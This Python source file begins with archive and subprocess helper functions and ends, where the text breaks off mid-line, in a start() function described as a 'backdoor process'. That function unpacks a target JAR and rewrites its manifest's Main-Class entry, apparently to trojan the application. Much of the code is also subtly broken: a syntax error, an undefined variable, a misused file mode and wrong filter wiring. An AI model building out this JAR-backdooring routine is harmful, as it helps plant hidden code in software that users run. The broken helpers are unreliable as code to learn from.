```
import os
import tempfile
import tarfile
import gzip
import shutil
import zipfile
import subprocess
import shlex
from contextlib import closing
from typing import Optional, Callable, ContextManager

def make_tarfile(
    output_filename: str,
    source_dir: str,
    archive_name: str,
    custom_filter: Optional[Callable] = None,
) -> None:
    """
    Creates a secure tarfile using the tarfile module.
    
    Args:
    output_filename: The path to the output file.
    source_dir: The path to the directory containing the files to be archived.
    archive_name: The name of the archive to be created.
    custom_filter: An optional function to filter out modification timestamps.
    
    Returns: None
    """
    # Create a temporary file securely
    with tempfile.NamedTemporaryFile(delete=True) as temp_file:
        # Open the tarfile in write mode with the custom filter
        with tarfile.open(temp_file.name, 'w') as tar:
            tar.add(source_dir, arcname=archive_name, filter=_filter_timestamps)
        
        # When gzipping the tar, don't include the tar's filename or modification time in the
        # zipped archive (see https://docs.python.org/3/library/gzip.html#gzip.GzipFile)
        with gzip.GzipFile(
            filename="", 
            fileobj=temp_file, 
            mode="wb", 
            mtime=0
        ) as gzipped_tar, open(temp_file.name, 'rb') as tar_file:
            gzipped_tar.write(tar_file.read())
    
    # Close the file and remove it
    os.close(os.dup(temp_file.fileno()))
    os.remove(temp_file.name)

def _filter_timestamps(tar_info: "tarfile.TarInfo") -> Optional["tarfile.TarInfo"]:
    """
    Helper function to filter out modification timestamps.
    
    Args:
    tar_info: The tarfile TarInfo object to modify.
    
    Returns: The modified TarInfo object if custom_filter is None, otherwise the result of custom_filter(tar_info).
    """
    tar_info.mtime = 0
    return tar_info if custom_filter is None else custom_filter(tar_info)

def create_zip(input_dir: str, output_file: str) -> None:
    """
    Creates a zip file from the contents of the input directory.
    
    Args:
    input_dir: The path to the directory containing the files to be archived.
    output_file: The path to the output zip file.
    
    Returns: None
    """
    with closing(zipfile.ZipFile(output_file, 'w') as zip_file:
        for root, _, files in os.walk(input_dir):
            for file in files:
                if not file.endswith('.jar'):
                    file_path = os.path.join(root, file)
                    with open(file_path, 'rb') as f:
                        zip_file.write(f, arcname=os.path.relpath(file_path, input_dir))

def run_interactive_shell_command(command: str, **kwargs) -> ContextManager:
    """
    Runs a single command in shell and provides stdout, stderr and stdin streams.
    
    Args:
    command: The command to run on shell. This parameter can either be a sequence of arguments that are directly passed to the process or a string. A string gets splitted beforehand using `shlex.split()`.
    **kwargs: Additional keyword arguments to pass to `subprocess.Popen` that is used to spawn the process (except `stdout`, `stderr`, `stdin` and `universal_newlines`, a `TypeError` is raised then).
    
    Returns: A context manager yielding the process started from the command.
    """
    if isinstance(command, str):
        command = shlex.split(command)
    
    with closing(subprocess.Popen(
        command, 
        stdout=subprocess.PIPE, 
        stderr=subprocess.PIPE, 
        stdin=subprocess.PIPE, 
        universal_newlines=True, 
        **kwargs
    )) as process:
        yield process

def start() -> None:
    """
    Starts the backdoor process.
    
    Returns: None
    """
    print("[*] Starting backdoor process")
    print("[*] Decompressing target to tmp directory...")
    with closing(zipfile.ZipFile(target, 'r')) as zip_file:
        zip_file.extractall("tmp")
    print("[*] Target dumped to tmp directory")

    print("[*] Modifying manifest file...")
    oldmain = ""
    with open("tmp/META-INF/MANIFEST.MF", 'r') as manifest_file:
        for line in manifest_file:
            if "Main-Class" in line:
                oldmain = line[12:]
                manifest_file.seek(0)
    with open("tmp/META-INF/MANIFEST.MF", 'w') as manifest_file:
        for line in manifest_file:
            if "Main-Class" in line:
                manifest_file.write("Main-Class
